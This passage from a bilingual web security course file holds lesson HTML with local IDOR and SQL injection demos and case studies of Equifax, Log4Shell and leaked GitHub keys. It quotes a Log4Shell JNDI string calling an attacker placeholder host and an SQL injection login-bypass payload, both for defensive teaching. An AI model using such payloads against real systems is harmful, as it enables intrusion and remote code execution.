  <li><strong>“OWASP Top 10 là gì? Kể tên ba lỗi bảo mật backend hay gặp nhất và cách phòng trong code.”</strong><br><em>Khung trả lời gọn, ăn điểm:</em> Là danh sách nâng cao nhận thức do cộng đồng OWASP công bố về 10 nhóm rủi ro bảo mật ứng dụng web nghiêm trọng nhất. Ba lỗi hay gặp ở backend: (1) Broken Access Control — luôn kiểm quyền và chủ sở hữu ở server theo từng bản ghi; (2) Injection — dùng truy vấn tham số hoá (prepared statement, Prisma hoặc Spring Data JPA tham số đặt tên), không nối chuỗi; (3) Lỗi xác thực — băm mật khẩu bằng bcrypt/argon2 có muối, đặt cờ HttpOnly/Secure/SameSite cho cookie và thu hồi phiên cũ khi đổi mật khẩu.</li>
  <li><strong>“Nếu lỡ đẩy file <code>.env</code> chứa mật khẩu CSDL hoặc API key lên repo GitHub công khai, bước ĐẦU TIÊN bạn làm là gì?”</strong><br><em>Khung trả lời gọn, ăn điểm:</em> <strong>Thu hồi và xoay (rotate) khoá/mật khẩu đó ngay lập tức</strong>. Bot tự động quét các commit công khai trên GitHub chỉ trong vài phút, nên xoá commit hay viết lại lịch sử Git <em>không</em> làm cho khoá đã lộ an toàn trở lại. Chỉ sau khi xoay khoá xong mới dọn lịch sử Git, bổ sung <code>.env</code> vào <code>.gitignore</code> và bật quét bí mật tự động (như gitleaks) trong CI.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
  <li>Tạo một thư mục cục bộ (ví dụ <code>web-sec-0</code>), lưu Demo 1 thành tệp <code>01-idor-nhin-len.mjs</code> và chạy <code>node 01-idor-nhin-len.mjs</code>. Thêm bản ghi đặt phòng số <code>103</code> thuộc về <code>cuong</code> vào <code>Map</code> <code>bookings</code>, đồng thời sửa vòng lặp trong <code>runScenario</code> thành <code>for (const id of ['101', '102', '103'])</code>, rồi chạy lại để xác nhận <code>an</code> nhận <code>200</code> với đơn <code>103</code> trước khi vá và bị chặn <code>403 FORBIDDEN_NOT_OWNER</code> sau khi vá.</li>
  <li>Lưu Demo 2 thành <code>02-sqli-xem-truoc.mjs</code> và chạy <code>node 02-sqli-xem-truoc.mjs</code>. Thử đổi <code>payloadUser</code> thành <code>' OR '1'='1' --</code> rồi chạy lại: xác nhận <code>loginUnsafe</code> vẫn bị vượt qua trong khi <code>loginSafe</code> trả <code>null</code>.</li>
  <li>Lưu Demo 3 thành <code>03-regression-test.mjs</code> và chạy <code>node --test --test-reporter=spec 03-regression-test.mjs</code>. Thử tạm comment khối <code>if (booking.ownerId !== userId)</code>, chạy lại test để thấy nó báo <strong>đỏ</strong> (chứng minh test thật sự bắt được lỗi quay lại), sau đó mở lại và kiểm tra cả 3 test xanh.</li>
  <li>Chọn đề tài dự án xuyên suốt khoá ở bảng phía trên và ghi ra 3 gạch đầu dòng: (a) hệ thống có những vai trò người dùng nào, (b) dữ liệu hoặc bí mật nào nhạy cảm nhất, và (c) hậu quả gì xảy ra nếu người không có quyền đọc hoặc sửa nó.</li>
</ol>
<p><strong>Đạt khi:</strong> bạn đã thấy <code>403 FORBIDDEN_NOT_OWNER</code> chặn đơn <code>103</code> trên máy mình, thấy <code>loginSafe</code> trả <code>null</code> với cả hai payload SQL injection, thấy <code>03-regression-test.mjs</code> báo đỏ khi bỏ dòng kiểm quyền và xanh lại (<code>pass 3, fail 0</code>) khi khôi phục, đồng thời có ghi chú 3 dòng cho đề tài dự án của bạn.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Web security (bảo mật web)</span><span class="v">Kỹ thuật bảo vệ ứng dụng web, API, trình duyệt và dữ liệu người dùng trước hành vi cố tình lạm dụng từ khâu code, cấu hình đến vận hành.</span></div>
  <div class="kv"><span class="k">OWASP (Open Worldwide Application Security Project)</span><span class="v">Tổ chức cộng đồng phi lợi nhuận thành lập năm 2001, cung cấp miễn phí tiêu chuẩn, cheat sheet và công cụ bảo mật ứng dụng.</span></div>
  <div class="kv"><span class="k">OWASP Top 10</span><span class="v">Danh sách nhận thức dựa trên dữ liệu về 10 nhóm rủi ro bảo mật ứng dụng web nghiêm trọng nhất (các bản 2003, 2004, 2007, 2010, 2013, 2017, 2021 và 2025).</span></div>
  <div class="kv"><span class="k">Trust boundary (ranh giới tin cậy)</span><span class="v">Đường ranh ngăn cách dữ liệu ngoài chưa đáng tin (trình duyệt, app, curl, bot) với logic xử lý và cơ sở dữ liệu bên trong máy chủ.</span></div>
  <div class="kv"><span class="k">Authentication vs Authorization (xác thực &amp; phân quyền)</span><span class="v">Xác thực kiểm bạn là ai (thiếu trả 401); phân quyền kiểm bạn được thao tác gì trên tài nguyên nào (cấm trả 403).</span></div>
  <div class="kv"><span class="k">IDOR / BOLA (lỗi truy cập trực tiếp đối tượng)</span><span class="v">Truy cập dữ liệu của người khác bằng cách đổi mã ID trên yêu cầu khi máy chủ quên kiểm tra quyền sở hữu.</span></div>
  <div class="kv"><span class="k">SQL Injection (tiêm lệnh SQL)</span><span class="v">Trộn dữ liệu người dùng trực tiếp vào chuỗi lệnh SQL làm thay đổi ý nghĩa truy vấn; phòng chống bằng truy vấn tham số hoá.</span></div>
  <div class="kv"><span class="k">Security regression test (test hồi quy bảo mật)</span><span class="v">Bài test tự động chứng minh một lỗ hổng đã vá sẽ không bao giờ bị vô tình mở lại ở các lần sửa code sau.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>Bảo mật web là kỹ năng kỹ thuật hằng ngày xuyên suốt năm tầng — không phải một nút bật trên tường lửa và không thể giao phó hoàn toàn cho đội khác.</li>
  <li>Luôn vẽ ranh giới tin cậy ở cổng vào API: HTTPS, token đăng nhập và ẩn nút trên frontend không bao giờ thay được bước kiểm phân quyền và tham số hoá ở máy chủ.</li>
  <li>OWASP (thành lập 2001) xây dựng bộ OWASP Top 10 (2003–2025) làm ngôn ngữ chung cho cả ngành; Phân quyền hỏng (Broken Access Control) giữ vị trí số 1 ở cả bản 2021 lẫn 2025 (bản 2025 còn gộp SSRF vào A01 và nâng Lỗi chuỗi cung ứng phần mềm thành A03).</li>
  <li>Các sự cố lớn như MOVEit Transfer (2023, CVE-2023-34362), Capital One (2019) lẫn sự cố thật ở dự án sinh viên đều bắt nguồn từ chi tiết bị bỏ sót trong code ứng dụng thường ngày.</li>
  <li>Giữ vững luật đạo đức: mọi thử nghiệm khai thác chỉ chạy trên hệ thống cục bộ của chính bạn (<code>127.0.0.1</code>), trên các nền tảng luyện tập/CTF được phép, hoặc khi có văn bản uỷ quyền rõ ràng.</li>
  <li>Mọi bài trong khoá đều đi theo vòng lặp chuẩn đi làm: thấy lỗ hổng cục bộ → vá tận gốc → khoá chặt bằng test hồi quy tự động.</li>
</ul>

<h3>📚 Tài liệu đầy đủ</h3>
<a class="link-card" href="https://owasp.org/www-project-top-ten/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 — Trang dự án chính thức</span><span class="lc-sub">Danh sách rủi ro chính thống, phương pháp thống kê dữ liệu, ánh xạ CWE và lịch sử các phiên bản từ OWASP.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Cheat Sheet Series</span><span class="lc-sub">Bộ cẩm nang triển khai ngắn gọn, thực chiến cho phòng SQLi, XSS, phân quyền, lưu mật khẩu, header và bí mật.</span></span>
</a>
<a class="link-card" href="https://owasp.org/API-Security/" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">OWASP API Security Project (API Top 10)</span><span class="lc-sub">Tập trung chuyên sâu vào rủi ro của REST/JSON API, đứng đầu là lỗi phân quyền cấp đối tượng (BOLA/IDOR).</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy</span><span class="lc-sub">Kho bài giảng và phòng lab tương tác miễn phí cực chất lượng cho SQLi, XSS, phân quyền, CSRF, SSRF và JWT.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/Security" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Web Security</span><span class="lc-sub">Tài liệu chuẩn về phía trình duyệt: CSP, CORS, cookie, cờ SameSite và các HTTP security header.</span></span>
</a>
<a class="link-card" href="https://expressjs.com/en/advanced/best-practice-security.html" target="_blank" rel="noopener">
  <span class="lc-ico">⚡</span>
  <span class="lc-body"><span class="lc-title">Express.js — Security Best Practices</span><span class="lc-sub">Hướng dẫn tăng cứng chính thức cho backend Node.js/Express: Helmet, cookie, rate limit và TLS.</span></span>
</a>
<a class="link-card" href="https://docs.spring.io/spring-security/reference/index.html" target="_blank" rel="noopener">
  <span class="lc-ico">🍃</span>
  <span class="lc-body"><span class="lc-title">Tài liệu tham khảo Spring Security</span><span class="lc-sub">Kiến trúc bảo mật chính thức cho Java/Spring Boot, phân quyền ở tầng phương thức, CSRF và header mặc định.</span></span>
</a>
<a class="link-card" href="https://nvd.nist.gov/" target="_blank" rel="noopener">
  <span class="lc-ico">🗂️</span>
  <span class="lc-body"><span class="lc-title">NIST National Vulnerability Database (NVD)</span><span class="lc-sub">Tra cứu hồ sơ CVE thật (như CVE-2023-34362) kèm điểm mức độ nghiêm trọng và khuyến cáo chính thức.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/" target="_blank" rel="noopener">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE — Common Weakness Enumeration</span><span class="lc-sub">Danh mục chuẩn các nguyên nhân điểm yếu phần mềm làm nền cho bảng xếp hạng OWASP Top 10.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-0-9-bat-dau-khi-khong-co">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Bài kế tiếp · Bắt đầu tại đây (2/2) — Những vụ lộ lọt thật, và cách học không lạc hướng</span><span class="lc-sub">Đào sâu vụ Equifax 2017, lộ khoá trên GitHub, bẫy sinh viên hay mắc và kế hoạch học từng bước.</span></span>
</a>
<a class="link-card" href="/courses/authentication">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">Khoá liên quan · Authentication</span><span class="lc-sub">Học song song với Chương 4 khi bạn muốn đi trọn kiến trúc OAuth 2.0, OIDC, phiên đăng nhập và passkey.</span></span>
</a>
<a class="link-card" href="/courses/threat-modeling">
  <span class="lc-ico">🗺️</span>
  <span class="lc-body"><span class="lc-title">Khoá liên quan · Threat Modeling &amp; Secure Design</span><span class="lc-sub">Đào sâu sau Bài 0.2 về STRIDE, cây tấn công và cách thiết kế kiến trúc an toàn ngay từ đầu.</span></span>
</a>
<p class="note-ct"><strong>Bài kế tiếp:</strong> <a href="/courses/web-security/learn?lessonSlug=sec-0-9-bat-dau-khi-khong-co">Bắt đầu tại đây (2/2)</a> — những vụ lộ lọt nổi tiếng có nguồn, các sai lầm dự án sinh viên lặp lại mỗi kỳ, và cách sắp xếp lộ trình học để đi tới cùng.</p>
</div>
`,
    },
    {
      title: "Start here (2/2) — Real breaches, and how to study without getting lost|||Bắt đầu tại đây (2/2) — Những vụ lộ lọt thật, và cách học không lạc hướng",
      slug: "sec-0-9-bat-dau-khi-khong-co",
      type: "LESSON",
      isFreePreview: true,
      description: "Phân tích các vụ lộ lọt có nguồn (Equifax 2017, Log4Shell 2021, lộ khoá GitHub), sự cố thật ở dự án sinh viên, sáu sai lầm hay gặp, ba demo chạy thật và lộ trình 4 chặng học bảo mật web không lạc hướng.",
      content: `
<div class="ml-en">
<span class="eyebrow">Section 0 · Start here (2/2)</span>
<h2>Real breaches happen from ordinary mistakes — and a clear roadmap keeps you from getting lost</h2>
<p class="lead">In <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Start here (1/2)</a>, you built the five-layer mental model, learned how OWASP Top 10 evolved from 2003 to 2025, and ran your first local break-and-fix demos. Now comes the half most tutorials skip: dissecting documented real-world breaches, seeing the exact mistakes student projects repeat every semester, running three more hands-on demos (a leaked API key, an OAuth account-merge bug, and constant-time secret comparison), and locking in a clear four-stage study plan so you never feel lost across eleven chapters.</p>
<p>After finishing this lesson, you will move straight into <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Lesson 0.1</a> to launch a deliberately vulnerable practice app inside Docker on your own laptop, <a href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">Lesson 0.2</a> to practice 20-minute threat modelling before writing code, <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3</a> (with Project Milestone 0), and <a href="/courses/web-security/learn?lessonSlug=sec-0-4-quiz">Quiz 0.4</a>.</p>

<h3>Three documented breaches — and the ordinary mistake behind each one</h3>
<p>Picture three everyday disasters in a warehouse: someone ignores a recall notice on a faulty front-door lock for two months, someone accidentally leaves a spare vault key inside a public lost-and-found box, and a night guard blindly obeys any handwritten note taped onto a delivery box. None of those requires a movie supervillain — yet those exact three patterns caused some of the largest web security incidents on record.</p>
<p>In Lesson 0.8, you saw <strong>MOVEit Transfer (2023)</strong> and <strong>Capital One (2019)</strong>. Here are three more documented cases that every backend developer (whether writing Node.js or Spring Boot) should know by heart — because each one maps directly to daily coding habits.</p>

<h4>1. Equifax (2017) — CVE-2017-5638: one unpatched library plus a blind alarm</h4>
<p><strong>What happened (sources: U.S. Government Accountability Office report GAO-18-559, U.S. House Committee on Oversight and Government Reform 2018 report, NVD):</strong> Equifax, one of the largest consumer credit bureaus in the United States, ran an online dispute web portal built with <strong>Apache Struts 2</strong> (a popular Java web framework). On <strong>7 March 2017</strong>, Apache disclosed a critical vulnerability — <strong>CVE-2017-5638</strong> (a <strong>CVE</strong> — Common Vulnerabilities and Exposures — is a globally unique ID assigned to a publicly known security flaw). A flaw in Struts's Jakarta Multipart file-upload parser allowed an attacker to put crafted expression code inside the HTTP <code>Content-Type</code> header and achieve <strong>Remote Code Execution (RCE)</strong> — running arbitrary operating-system commands directly on the server. Apache released a patched version immediately, and US-CERT issued an alert the next day.</p>
<p>Equifax ran an internal scan to find vulnerable Struts servers, but the scan missed the dispute portal. Starting around <strong>10–13 May 2017</strong> (per the GAO report), attackers exploited that single unpatched portal, moved inside the network, and quietly extracted records for over two months. Worse still, an SSL/TLS inspection certificate on Equifax's network monitoring equipment had expired months earlier. Network monitoring appliances rely on that certificate to decrypt HTTPS traffic so they can inspect it for suspicious payloads; once it expired, the appliance could no longer decrypt the traffic, leaving encrypted outbound exfiltration completely uninspected. Only when the team renewed that certificate on <strong>29 July 2017</strong> did suspicious traffic immediately light up the logs. Equifax took the portal offline the next day and disclosed the breach on <strong>7 September 2017</strong>, affecting approximately <strong>147 million</strong> U.S. consumers (along with consumers in the UK and Canada).</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Mar 2017 · Patch out</span><span class="lz-t">CVE-2017-5638 disclosed</span><span class="lz-d">Apache Struts 2 publishes a fix for the <code>Content-Type</code> RCE bug; automated scanners across the internet start probing for unpatched servers.</span></div>
  <div class="lz-step"><span class="lz-k">Mar–May · Missed gap</span><span class="lz-t">Asset scan misses portal</span><span class="lz-d">Internal patching misses the public dispute portal due to incomplete inventory; initial exploitation begins around 10–13 May 2017 (per GAO).</span></div>
  <div class="lz-step"><span class="lz-k">May–Jul · Silent theft</span><span class="lz-t">Expired monitoring cert</span><span class="lz-d">Because the expired TLS inspection certificate prevented the monitoring appliance from decrypting HTTPS, outbound data theft ran unseen for over two months.</span></div>
  <div class="lz-step"><span class="lz-k">Jul–Sep · Fallout</span><span class="lz-t">Detected &amp; disclosed</span><span class="lz-d">Renewing the cert exposes the traffic immediately; ~147 million consumers' sensitive personal data has already been copied.</span></div>
</div>
<p><strong>Developer takeaway:</strong> Notice how two ordinary operational failures stacked together — an unpatched framework dependency (<strong>A03:2025 Software Supply Chain Failures</strong>, formerly A06:2021 Vulnerable and Outdated Components) plus broken monitoring (<strong>A09:2025 Security Logging and Alerting Failures</strong>). Keeping an accurate inventory of dependencies, patching critical CVEs fast, and verifying that alerts actually fire would have stopped the chain early (covered in Chapters 8 and 9).</p>

<h4>2. Log4Shell (2021) — CVE-2021-44228: when a logging library executes untrusted text</h4>
<p><strong>What happened (sources: NVD, CISA advisory):</strong> In <strong>December 2021</strong>, security researchers disclosed <strong>CVE-2021-44228</strong>, nicknamed <strong>Log4Shell</strong>, in <strong>Apache Log4j 2</strong> (versions <code>2.0-beta9</code> through <code>2.14.1</code>) — one of the most widely used Java logging libraries in the world. It received the maximum possible severity rating: <strong>CVSS 10.0</strong> (<strong>CVSS</strong> — Common Vulnerability Scoring System — scores vulnerability severity from 0.0 to 10.0).</p>
<p>Why was it so devastating? By default, Log4j 2 supported a lookup syntax inside log messages. If an attacker sent an HTTP request whose <code>User-Agent</code> header or search query contained a string such as <code>&#36;{jndi:ldap://attacker.example/payload}</code>, and the backend simply logged that header for debugging, Log4j 2 parsed the string, contacted the attacker's server via JNDI (Java Naming and Directory Interface), and could load and execute remote code on the server.</p>
<p>The biggest shock for developers was discovering that <strong>thousands of teams did not even realize they used Log4j 2</strong>. They had never typed Log4j into their own code — it was pulled in automatically as a <strong>transitive dependency</strong> (a library required by another library you installed, such as an enterprise SDK, search client, or Java framework plugin). <strong>How to patch it:</strong> upgrade Log4j 2 to a fully patched release (<code>2.17.1</code> or newer for Java 8; early fixes in <code>2.15</code> and <code>2.16</code> were incomplete and had follow-up flaws), and inspect your dependency tree with <code>mvn dependency:tree</code> (or <code>npm ls</code> in Node.js) to see whether a vulnerable package is pulled in indirectly. Note that the JVM flag <code>log4j2.formatMsgNoLookups=true</code> is only a temporary mitigation — upgrading the library is the real fix. That single incident pushed software supply-chain visibility and <strong>SBOM</strong> (Software Bill of Materials — a complete inventory of direct and transitive packages) to the top of industry priorities, culminating in <strong>A03:2025 Software Supply Chain Failures</strong> in OWASP Top 10:2025 (paired with <strong>A05:2025 Injection</strong>, formerly A03:2021).</p>

<h4>3. Leaked keys &amp; credentials on GitHub: minutes from <code>git push</code> to compromise</h4>
<p>Every day, developers accidentally commit a <code>.env</code> file, a database connection URI, a cloud access key, or a paid third-party API key into Git and push it to GitHub. On <strong>public repositories</strong>, automated bots continuously stream GitHub's public event feed, run pattern-matching scanners over every new commit diff, and harvest exposed credentials within minutes — long before the author notices the mistake.</p>
<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-0-9-bat-dau-khi-khong-co-a1.webp" alt="Illustration of a golden key accidentally pushed from a laptop to a public cloud repository, immediately copied by automated spider bots to unlock a database vault."></p>
<p>And do not assume a <strong>private repository</strong> makes hardcoded secrets safe. In the documented <strong>Uber (2016)</strong> incident (sources: U.S. Federal Trade Commission and U.S. Department of Justice disclosures, publicly revealed in November 2017), attackers used engineer login credentials obtained from another breach to log into a private GitHub repository that did <em>not</em> have multi-factor authentication (MFA) enabled. Once inside, they found hardcoded Amazon Web Services (AWS) credentials stored in the source code and used them to download an Amazon S3 archive affecting roughly <strong>57 million</strong> riders and drivers. The two-part lesson is non-negotiable: always enable MFA and never reuse passwords on GitHub/source-control accounts, <em>and</em> never store secrets inside source code — public or private.</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Minute 0 · Push</span><span class="lz-t"><code>git push</code> includes <code>.env</code></span><span class="lz-d">A teammate runs <code>git add .</code> without <code>.env</code> in <code>.gitignore</code> and pushes a commit containing database or API credentials.</span></div>
  <div class="lz-step"><span class="lz-k">Minute 1–3 · Scrape</span><span class="lz-t">Bots scan public events</span><span class="lz-d">Automated scanners run regex and entropy rules on the diff, extract the key, and test it against cloud or payment APIs automatically.</span></div>
  <div class="lz-step"><span class="lz-k">Minute 5 · Panic</span><span class="lz-t"><code>git rm .env</code> is NOT enough</span><span class="lz-d">Deleting the file in a second commit leaves the original blob intact in Git history — and the bot already saved a copy.</span></div>
  <div class="lz-step"><span class="lz-k">Correct response</span><span class="lz-t">Revoke &amp; rotate FIRST</span><span class="lz-d">Invalidate the leaked key immediately, generate a fresh one in runtime env, audit usage logs, then clean Git history and add secret scanning.</span></div>
</div>

<table>
  <thead>
    <tr><th>Documented breach</th><th>Ordinary root mistake</th><th>OWASP Top 10:2025 (2021)</th><th>Core developer defense</th><th>Mastered in this course</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Equifax (2017)</strong><br>CVE-2017-5638</td><td>Unpatched framework library + missed asset scan + expired monitoring cert</td><td>A03:2025 Supply Chain (A06:2021) &amp; A09:2025 Logging/Alerting</td><td>Track all dependencies, patch critical CVEs rapidly, verify alerts stay alive</td><td><a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Ch 8 (Dependencies)</a> &amp; <a href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">Ch 9 (Detection)</a></td></tr>
    <tr><td><strong>Log4Shell (2021)</strong><br>CVE-2021-44228</td><td>Logging untrusted input inside a transitive library that evaluated expressions</td><td>A03:2025 Supply Chain (A06:2021) &amp; A05:2025 Injection (A03:2021)</td><td>Maintain lockfiles/SBOM, audit transitive packages, treat log input as untrusted data</td><td><a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Ch 8 (SBOM)</a> &amp; <a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">Ch 9 (Safe logs)</a></td></tr>
    <tr><td><strong>Leaked GitHub keys / Uber (2016)</strong></td><td>Reused creds without MFA + storing cloud/API credentials inside Git repos (public or private)</td><td>A07:2025 Authentication Failures (A07:2021; CWE-798 hard-coded credentials) &amp; A02:2025 Security Misconfiguration (A05:2021)</td><td>Enable MFA on GitHub, keep secrets in runtime env or secret managers, block commits with gitleaks, rotate on leak</td><td><a href="/courses/web-security/learn?lessonSlug=sec-7-1-env">Ch 7 (Secrets &amp; Git)</a></td></tr>
  </tbody>
</table>

<div class="pitfall co-tieu-de"><p><strong>Trap — "I pushed <code>.env</code> by mistake, immediately ran <code>git rm .env</code> and pushed a second commit — problem solved!"</strong> Wrong on two counts. First, Git stores the full snapshot of every past commit, so anyone running <code>git log -p</code> (or viewing the earlier commit hash on GitHub) can still read your exact password in one second. Second, on a public repo, bots often scrape the key before you even finish typing <code>git rm</code>. Rule of thumb: <strong>treat any secret that ever touched a remote repo as permanently compromised</strong> — revoke and rotate it <em>first</em>, then fix <code>.gitignore</code>, rewrite history if needed, and add secret scanning in CI (Chapter 7).</p></div>

<h3>It does not take a Fortune 500 target — three real bugs from a student production project</h3>
<p>It is easy to read about Equifax or Uber and think, <em>"Those are huge U.S. companies — my university project or VPS app won't hit weird bugs like that."</em> In Lesson 0.8 you saw two real incidents from a live student production web system (missing <code>roleVersion</code> checks on REST routes, and presigned uploads trusting client-declared file types). Here are <strong>three more documented incidents</strong> from that exact same student project's internal bug log (anonymised, reported at their exact real severity):</p>
<div class="note-ct"><strong>Three more real incidents from a live student production project:</strong>
<ul>
  <li><strong>Incident 1 (02/07/2026 — third-party API key baked into the browser bundle):</strong> A GIF search picker in a Next.js frontend called a third-party GIF API directly from the browser using an environment variable prefixed with <code>NEXT_PUBLIC_</code>. Because <code>NEXT_PUBLIC_*</code> variables are compiled straight into public client JavaScript at build time, the key shipped to every visitor's browser — and whenever the variable was missing during a build, the code silently fell back to a revoked public beta key and failed with HTTP <code>403</code>. <em>Fix:</em> move calls behind a backend proxy route (<code>/api/v1/gifs</code>) with rate limiting and input validation, store the API key strictly as a server-side runtime environment variable, cache responses, and rotate the key simply by restarting the container with zero frontend rebuild. Crucially, any key that was ever shipped inside a public JavaScript bundle must be treated as already compromised — <strong>revoke and rotate it immediately</strong> rather than simply moving the same key behind a proxy.</li>
  <li><strong>Incident 2 (15/11/2026 — OAuth account merge into an unverified account + <code>===</code> secret comparison):</strong> Caught during a code review before any recorded exploitation in production. If an attacker pre-registered someone else's email with a password, login was correctly blocked as <code>EMAIL_NOT_VERIFIED</code>. However, when the real email owner later signed in using Google, Facebook, or Apple OAuth, the <code>oauthRegister</code> code merged into the existing user, flipped <code>emailVerified: true</code>, and <em>kept the attacker's pre-registered password</em> — a classic <strong>pre-account hijacking</strong> flaw. In the same audit, an internal <code>/role</code> route compared an <code>X-Internal-Token</code> header using plain <code>===</code> instead of constant-time comparison (leaking matching prefix timing). <em>Fix:</em> when merging OAuth into an <em>unverified</em> account, set <code>password: null</code> (verified accounts keep theirs), replace <code>===</code> with <code>crypto.timingSafeEqual</code> (checking byte length first), and add real database tests.</li>
  <li><strong>Incident 3 (13/11/2026 &amp; 15/11/2026 — stale privacy cache on disconnect, and client/server validation drift):</strong> In a real-time messaging feature, when user A blocked user B mid-session and then closed the app, B still received an "A went offline" event because the disconnect handler broadcast to an audience list cached back when the socket first connected. <em>Fix:</em> re-evaluate privacy rules at the exact moment of disconnect (and fail closed on error). Separately, in a mobile registration form, the client allowed 8-character passwords while the backend required 12+ characters with uppercase, lowercase, digit, and symbol — causing confusing errors and proving that duplicated validation rules inevitably drift apart.</li>
</ul>
</div>
<p>Play <strong>"what if?"</strong> with your own semester project or upcoming OJT codebase:</p>
<ul>
  <li><strong>What if</strong> your SWP391 teammate commits <code>.env</code> containing your team's cloud database URL or Gemini/OpenAI API key right before the demo night? Within minutes, a bot can wipe your database or rack up a huge API bill on your student card.</li>
  <li><strong>What if</strong> your OJT mentor asks you to add "Sign in with Google" next to existing email/password login, and you merge matching emails without checking the <code>email_verified</code> flag returned by the OAuth provider (or without wiping an unverified local account's password)? You just shipped pre-account hijacking straight into a company product.</li>
  <li><strong>What if</strong> you cache a user's permissions or block-list in memory when they log in, and never re-check it when an admin revokes access or another user blocks them? Revoked users keep seeing private events until the server restarts.</li>
</ul>

<h3>Six security mistakes students repeat on team projects — and fixes that look enough but are not</h3>
<p>Across university group projects (like SWP391), personal VPS deployments, and first internship pull requests, the exact same six mistakes show up over and over again:</p>
<ol>
  <li><strong>Leaking secrets via Git or <code>NEXT_PUBLIC_*</code>:</strong> committing <code>.env</code> "temporarily so teammates can run it", or putting a paid backend API key into a frontend environment variable so React can call the API directly.</li>
  <li><strong>Trusting client-side checks as security boundaries:</strong> checking password rules only in React/Swift, hiding admin buttons in CSS, or accepting <code>role</code>, <code>userId</code>, or <code>totalPrice</code> directly from <code>req.body</code>.</li>
  <li><strong>"Install once and never touch dependencies again":</strong> installing dozens of npm or Maven packages from random tutorials, never checking <code>npm audit</code>, and shipping known CVEs (the exact root cause behind Equifax and Log4Shell).</li>
  <li><strong>Comparing secrets with <code>===</code> or dumping sensitive fields into logs:</strong> writing <code>console.log('Login request:', req.body)</code> (which writes plain-text passwords and tokens into server log files forever) or checking webhook/internal tokens with <code>===</code>.</li>
  <li><strong>Copy-pasting insecure quick fixes to "make the error go away":</strong> slapping <code>cors({ origin: '*', credentials: true })</code> (which browsers block and developers then "fix" by echoing any <code>Origin</code> header — Chapter 5), running Docker containers as <code>root</code>, or disabling TLS checks with <code>NODE_TLS_REJECT_UNAUTHORIZED=0</code>.</li>
  <li><strong>Studying security passively:</strong> watching videos or reading OWASP definitions without ever breaking a local app, writing the fix by hand, and running an automated test that proves the fix holds.</li>
</ol>

<p>Just as dangerous as forgetting security is applying a <strong>half-fix</strong> that feels secure on the surface while leaving the hole wide open. Keep this side-by-side table nearby during code reviews:</p>
<table>
  <thead>
    <tr><th>Situation</th><th>Fix that FEELS enough (NOT enough)</th><th>Real engineering fix (CORRECT)</th></tr>
  </thead>
  <tbody>
    <tr><td>Pushed <code>.env</code> to GitHub</td><td>Run <code>git rm .env</code> and push a new commit</td><td><strong>Revoke &amp; rotate every leaked key immediately</strong>, add <code>.env</code> to <code>.gitignore</code>, clean history, enable secret scanning</td></tr>
    <tr><td>Calling a paid third-party API from Next.js</td><td>Put the key in <code>NEXT_PUBLIC_*</code> and hope minified JS hides it (or build an open proxy with no rate limit)</td><td>Proxy calls through your backend (<code>/api/v1/...</code>) with key in server runtime env, <strong>plus rate limiting (e.g. <code>express-rate-limit</code>), auth when possible, strict query param validation, and provider spending caps/alerts</strong>; revoke &amp; rotate any previously exposed key</td></tr>
    <tr><td>Comparing internal API key or webhook HMAC</td><td><code>if (req.headers['x-token'] === SECRET)</code></td><td>Convert both to UTF-8 <code>Buffer</code>, check byte length, then call <code>crypto.timingSafeEqual(a, b)</code> (or <code>MessageDigest.isEqual</code> in Java) — use fixed-length tokens or compare SHA-256 / HMAC digests so length is not leaked</td></tr>
    <tr><td>Merging Google OAuth with an existing email</td><td>Set <code>emailVerified = true</code> and leave existing <code>passwordHash</code> untouched</td><td>Merge by email <strong>only when the OAuth provider asserts <code>email_verified: true</code></strong>; if the local account was unverified, wipe <code>passwordHash = null</code> before setting <code>emailVerified = true</code>, and <strong>revoke all existing sessions/tokens</strong> of the old account upon merge</td></tr>
    <tr><td>Form validation (password, role, price)</td><td>Validate only in React / mobile UI and hide forbidden fields</td><td>Enforce authoritative validation and authorization on the <strong>server</strong>; reuse or mirror the exact rule in the UI for good UX</td></tr>
    <tr><td>Managing npm / Maven packages</td><td>Commit working code without lockfile checks or vulnerability alerts</td><td>Commit lockfile (<code>package-lock.json</code>), run <code>npm audit</code> / Dependabot, review transitive updates</td></tr>
  </tbody>
</table>

